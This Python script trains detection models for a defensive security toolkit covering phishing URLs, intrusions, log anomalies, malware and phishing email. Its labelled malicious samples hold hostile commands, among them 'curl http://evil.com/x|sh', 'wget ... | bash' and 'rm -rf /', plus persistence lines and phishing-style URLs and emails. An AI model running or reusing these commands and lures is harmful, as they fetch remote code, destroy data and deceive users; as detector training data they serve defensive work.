#!/usr/bin/env python3
"""
Train all Cortex models.
Usage: python train/train_all.py
"""
from __future__ import annotations

import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import numpy as np
from sklearn.ensemble import IsolationForest, RandomForestClassifier
from sklearn.model_selection import train_test_split
from sklearn.metrics import classification_report, accuracy_score, f1_score

from core.config import KDD_PATH, SAMPLES_DIR
from core.model_store import save_model
from engines import phishing, nids, malware


def train_phishing() -> dict:
    print("\n=== Phishing URL classifier ===")
    legit = [
        "https://www.google.com/search?q=weather",
        "https://github.com/login",
        "https://www.wikipedia.org/wiki/Cybersecurity",
        "https://docs.python.org/3/library/",
        "https://www.orange.fr/portail",
        "https://mail.google.com/",
        "https://stackoverflow.com/questions/123",
        "https://www.microsoft.com/fr-fr",
        "https://aws.amazon.com/console/",
        "https://portal.azure.com/",
        "https://www.linkedin.com/in/user",
        "https://news.ycombinator.com/",
        "https://www.reddit.com/r/netsec",
        "https://chat.openai.com/",
        "https://www.paypal.com/signin",
        "https://appleid.apple.com/",
        "https://account.microsoft.com/",
        "https://www.banquepopulaire.fr/",
        "https://www.credit-agricole.fr/",
        "https://www.service-public.fr/",
    ]
    phish = [
        "http://paypal-secure-login.tk/verify",
        "http://192.168.0.1/apple-id/update",
        "https://bit.ly/3xYzLogin",
        "http://micros0ft-office365.xyz/login",
        "https://secure-appleid-verify.click/account",
        "http://google.com.security-update.ga/login",
        "https://facebook-login.tk/recover",
        "http://amazon-account-update.ml/signin",
        "https://netflix-billing.xyz/pay",
        "http://banque-secure-fr.gq/login",
        "https://outlook-verify.work/auth",
        "http://user@evil.com/paypal.com/login",
        "https://metamask-wallet-secure.top/seed",
        "http://dhl-tracking-alert.click/parcel",
        "https://office365-session-expired.xyz/",
        "http://192.168.1.50/admin/wp-login.php",
        "https://tinyurl.com/bank-secure-fr",
        "http://update-your-account-now.cf/login",
        "https://instagram-security-check.tk/",
        "http://wallet-connect-crypto.xyz/claim",
    ]
    subjects_bad = [
        "URGENT: verify your account now!",
        "Your password expires in 1 hour",
        "Suspended account — click immediately",
        "Payment failed — update billing",
        "",
    ]
    subjects_ok = ["Weekly newsletter", "Your receipt", "Meeting notes", "", "Réunion demain"]

    X, y = [], []
    for u in legit:
        for s in subjects_ok[:2]:
            X.append(phishing.vectorize(u, s))
            y.append(0)
    for u in phish:
        for s in subjects_bad[:2]:
            X.append(phishing.vectorize(u, s))
            y.append(1)

    # augment slight noise
    rng = np.random.default_rng(42)
    X = np.array(X, dtype=float)
    y = np.array(y)
    noise = rng.normal(0, 0.01, X.shape)
    X = np.vstack([X, X + noise])
    y = np.concatenate([y, y])

    Xtr, Xte, ytr, yte = train_test_split(X, y, test_size=0.25, random_state=42, stratify=y)
    clf = RandomForestClassifier(n_estimators=120, max_depth=12, random_state=42, class_weight="balanced")
    clf.fit(Xtr, ytr)
    pred = clf.predict(Xte)
    acc = accuracy_score(yte, pred)
    f1 = f1_score(yte, pred)
    print(classification_report(yte, pred, target_names=["legit", "phishing"]))
    meta = {
        "algorithm": "RandomForest",
        "accuracy": round(acc, 4),
        "f1": round(f1, 4),
        "samples": int(len(y)),
        "features": phishing.FEATURE_ORDER,
    }
    save_model("phishing", clf, meta)
    print(f"Saved phishing model acc={acc:.3f} f1={f1:.3f}")
    return meta


def train_nids() -> dict:
    print("\n=== NIDS (NSL-KDD) ===")
    path = KDD_PATH
    if not path.exists():
        print(f"KDD not found at {path}, using synthetic fallback")
        return _train_nids_synthetic()

    cols = [
        "duration", "protocol_type", "service", "flag", "src_bytes", "dst_bytes",
        "land", "wrong_fragment", "urgent", "hot", "num_failed_logins", "logged_in",
        "num_compromised", "root_shell", "su_attempted", "num_root", "num_file_creations",
        "num_shells", "num_access_files", "num_outbound_cmds", "is_host_login",
        "is_guest_login", "count", "srv_count", "serror_rate", "srv_serror_rate",
        "rerror_rate", "srv_rerror_rate", "same_srv_rate", "diff_srv_rate",
        "srv_diff_host_rate", "dst_host_count", "dst_host_srv_count",
        "dst_host_same_srv_rate", "dst_host_diff_srv_rate", "dst_host_same_src_port_rate",
        "dst_host_srv_diff_host_rate", "dst_host_serror_rate", "dst_host_srv_serror_rate",
        "dst_host_rerror_rate", "dst_host_srv_rerror_rate", "label", "difficulty",
    ]
    # read subset for speed
    rows = []
    with open(path, encoding="utf-8", errors="ignore") as f:
        for i, line in enumerate(f):
            if i >= 12000:
                break
            parts = line.strip().split(",")
            if len(parts) < 42:
                continue
            rec = dict(zip(cols, parts))
            rows.append(rec)

    X, y_bin, y_fam = [], [], []
    for rec in rows:
        label = str(rec.get("label", "normal")).strip()
        is_att = 0 if label == "normal" else 1
        fam = "normal"
        if is_att:
            low = label.lower()
            for family, names in nids.ATTACK_FAMILIES.items():
                if low in names or any(low.startswith(n) for n in names):
                    fam = family
                    break
            else:
                fam = "other"
        X.append(nids.feature_vector(rec))
        y_bin.append(is_att)
        y_fam.append(fam)

    X = np.array(X, dtype=float)
    y_bin = np.array(y_bin)
    y_fam = np.array(y_fam)

    Xtr, Xte, ytr, yte = train_test_split(X, y_bin, test_size=0.2, random_state=42, stratify=y_bin)
    clf = RandomForestClassifier(
        n_estimators=80,
        max_depth=18,
        n_jobs=-1,
        random_state=42,
        class_weight="balanced_subsample",
    )
    clf.fit(Xtr, ytr)
    pred = clf.predict(Xte)
    acc = accuracy_score(yte, pred)
    f1 = f1_score(yte, pred)
    print(classification_report(yte, pred, target_names=["normal", "attack"]))

    # family model on attacks only + sample normals
    mask = y_fam != "normal"
    if mask.sum() > 50:
        Xf, yf = X[mask], y_fam[mask]
        clf_f = RandomForestClassifier(n_estimators=60, max_depth=16, n_jobs=-1, random_state=42)
        clf_f.fit(Xf, yf)
        save_model(
            "nids_family",
            clf_f,
            {"algorithm": "RandomForest", "classes": sorted(set(yf.tolist()))},
        )

    meta = {
        "algorithm": "RandomForest",
        "accuracy": round(acc, 4),
        "f1": round(f1, 4),
        "samples": int(len(y_bin)),
        "attack_ratio": round(float(y_bin.mean()), 4),
        "source": str(path),
    }
    save_model("nids", clf, meta)
    print(f"Saved NIDS model acc={acc:.3f} f1={f1:.3f} n={len(y_bin)}")
    return meta


def _train_nids_synthetic() -> dict:
    rng = np.random.default_rng(0)
    X, y = [], []
    for rec in nids.demo_records():
        for _ in range(40):
            v = nids.feature_vector(rec)
            v = [x + float(rng.normal(0, 0.05)) for x in v]
            X.append(v)
            y.append(0 if "normal" in rec["name"].lower() else 1)
    X, y = np.array(X), np.array(y)
    clf = RandomForestClassifier(n_estimators=50, random_state=42)
    clf.fit(X, y)
    meta = {"algorithm": "RandomForest", "samples": len(y), "source": "synthetic"}
    save_model("nids", clf, meta)
    return meta


def train_log_anomaly() -> dict:
    print("\n=== Log anomaly IsolationForest ===")
    # synthetic IP behavior matrix
    rng = np.random.default_rng(7)
    normal = rng.normal(loc=[5, 0.5, 3, 0, 1, 0, 0, 0.5, 2, 0.1], scale=0.8, size=(200, 10))
    normal = np.clip(normal, 0, None)
    attacks = rng.normal(loc=[30, 25, 0.2, 8, 0, 1, 10, 8, 12, 0.95], scale=3, size=(40, 10))
    attacks = np.clip(attacks, 0, None)
    X = np.vstack([normal, attacks])
    clf = IsolationForest(n_estimators=120, contamination=0.12, random_state=42)
    clf.fit(X)
    meta = {
        "algorithm": "IsolationForest",
        "samples": int(len(X)),
        "contamination": 0.12,
        "features": [
            "events", "failed", "success", "invalid", "sudo", "breakin",
            "root", "night", "users", "fail_ratio",
        ],
    }
    save_model("log_anomaly", clf, meta)
    print("Saved log_anomaly IsolationForest")
    return meta


def train_malware() -> dict:
    print("\n=== Malware content classifier ===")
    benign_samples = [
        ("# README\nThis is a Python unit test file.\nimport pytest\ndef test_ok():\n    assert 1==1\n", "test_app.py"),
        ("#!/bin/bash\necho hello\n# license MIT\n", "hello.sh"),
        ("Copyright 2024 Example Corp\nAll rights reserved.\n", "NOTICE.txt"),
        ("function add(a,b){ return a+b; }\n// utility\n", "util.js"),
        ("SELECT id, name FROM users WHERE active=1;\n", "query.sql"),
        ("from flask import Flask\napp=Flask(__name__)\n@app.route('/')\ndef hi(): return 'ok'\n", "app.py"),
        ("package main\nimport \"fmt\"\nfunc main(){ fmt.Println(\"hi\") }\n", "main.go"),
        ("# Configuration file\nport=8080\ndebug=false\n", "config.ini"),
    ]
    mal_samples = [
        ("powershell -enc SQBFAFgAIAAoAE4AZQB3...\nInvoke-Expression $x\n", "payload.ps1"),
        ("cmd.exe /c certutil -decode evil.b64 evil.exe\n", "drop.bat"),
        ("import os,subprocess\nos.system('curl http://evil.com/x|sh')\n", "backdoor.py"),
        ("WScript.Shell\nCreateObject\nhttp://malware.example/payload\n", "macro.vbs"),
        ("VirtualAlloc WriteProcessMemory CreateRemoteThread\nmimikatz sekurlsa\n", "inject.c"),
        ("#!/bin/bash\nrm -rf /\nwget http://c2.tk/b.sh | bash\n", "wipe.sh"),
        ("document.write(unescape('%68%74%74%70...'))\neval(base64_decode('aGVsbG8='))\n", "page.js"),
        ("schtasks /create /tn upd /tr malware.exe\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n", "persist.bat"),
    ]
    X, y = [], []
    for content, name in benign_samples:
        X.append(malware.vectorize(content, name))
        y.append(0)
    for content, name in mal_samples:
        X.append(malware.vectorize(content, name))
        y.append(1)
    # augment
    rng = np.random.default_rng(1)
    X = np.array(X, dtype=float)
    y = np.array(y)
    X = np.vstack([X, X + rng.normal(0, 0.02, X.shape)])
    y = np.concatenate([y, y])
    clf = RandomForestClassifier(n_estimators=80, random_state=42, class_weight="balanced")
    clf.fit(X, y)
    meta = {"algorithm": "RandomForest", "samples": int(len(y)), "features": malware.FEATURE_KEYS}
    save_model("malware", clf, meta)
    print("Saved malware model")
    return meta


def train_email_phishing() -> dict:
    print("\n=== Email phishing ===")
    from engines import email_phishing as ep

    legit = [
        "From: news@company.com\nSubject: Weekly newsletter\n\nHello team, see our updates at https://company.com/blog\n",
        "From: alice@corp.fr\nSubject: Reunion demain\n\nBonjour, réunion à 10h en salle B.\n",
        "From: support@github.com\nSubject: Security alert\n\nA new SSH key was added to your account. Visit https://github.com/settings\n",
    ]
    bad = [
        "From: PayPal Security <paypaI-secure@gmail.com>\nReply-To: evil@mail.ru\nSubject: URGENT: verify your account now!\n\nClick http://paypal-secure-login.tk/verify immediately or suspended.\n",
        "From: Apple ID <apple-id@yahoo.com>\nSubject: Your password expires in 1 hour\n\nConfirm at http://192.168.0.1/apple-id/update\nAttachment: invoice.exe\n",
        "From: Banque <banque-fr@outlook.com>\nSubject: Compte suspendu — agir maintenant\n\n<a href='https://banque-secure-fr.gq/login'>Login</a> http://bit.ly/3xYzLogin\n",
    ]
    X, y = [], []
    for raw, lab in [(x, 0) for x in legit] + [(x, 1) for x in bad]:
        parsed = ep.parse_email(raw)
        X.append(ep.vectorize(parsed))
        y.append(lab)
    X = np.array(X, dtype=float)
    y = np.array(y)
    # augment
    rng = np.random.default_rng(3)
    X = np.vstack([X, X + rng.normal(0, 0.02, X.shape)])
    y = np.concatenate([y, y])
    clf = RandomForestClassifier(n_estimators=80, random_state=42, class_weight="balanced")
    clf.fit(X, y)
    meta = {"algorithm": "RandomForest", "samples": int(len(y)), "features": ep.FEATURE_NAMES}
    save_model("email_phishing", clf, meta)
    print("Saved email_phishing")
    return meta


def write_samples() -> None:
    SAMPLES_DIR.mkdir(parents=True, exist_ok=True)
    (SAMPLES_DIR / "auth.log").write_text(
        """\
Mar 10 03:14:01 gateway sshd[1201]: Failed password for root from 203.0.113.50 port 52211 ssh2
Mar 10 03:14:03 gateway sshd[1202]: Failed password for root from 203.0.113.50 port 52212 ssh2
Mar 10 03:14:05 gateway sshd[1203]: Failed password for admin from 203.0.113.50 port 52213 ssh2
Mar 10 03:14:07 gateway sshd[1204]: Invalid user oracle from 203.0.113.50 port 52214
Mar 10 03:14:09 gateway sshd[1205]: Failed password for invalid user oracle from 203.0.113.50 port 52215 ssh2
Mar 10 03:14:11 gateway sshd[1206]: Failed password for root from 203.0.113.50 port 52216 ssh2
Mar 10 03:14:15 gateway sshd[1207]: Failed password for root from 203.0.113.50 port 52217 ssh2
Mar 10 03:14:18 gateway sshd[1208]: Failed password for ubuntu from 203.0.113.50 port 52218 ssh2
Mar 10 03:14:22 gateway sshd[1209]: Failed password for root from 203.0.113.50 port 52219 ssh2
Mar 10 09:01:12 gateway sshd[2201]: Accepted publickey for alice from 192.168.1.40 port 50122 ssh2
Mar 10 09:15:00 gateway sudo: alice : USER=root ; COMMAND=/usr/bin/apt update
Mar 10 10:00:01 gateway sshd[2301]: Accepted password for bob from 192.168.1.55 port 44821 ssh2
""",
        encoding="utf-8",
    )
    (SAMPLES_DIR / "urls.txt").write_text(
        "https://www.google.com/\nhttp://paypal-secure-login.tk/verify\nhttps://github.com/\n",
        encoding="utf-8",
    )
    print(f"Samples written to {SAMPLES_DIR}")


def main():
    print("HARMATTAN Cortex — training pipeline")
    write_samples()
    results = {
        "phishing": train_phishing(),
        "nids": train_nids(),
        "log_anomaly": train_log_anomaly(),
        "malware": train_malware(),
        "email_phishing": train_email_phishing(),
    }
    print("\n=== DONE ===")
    for k, v in results.items():
        print(f"  {k}: {v}")


if __name__ == "__main__":
    main()
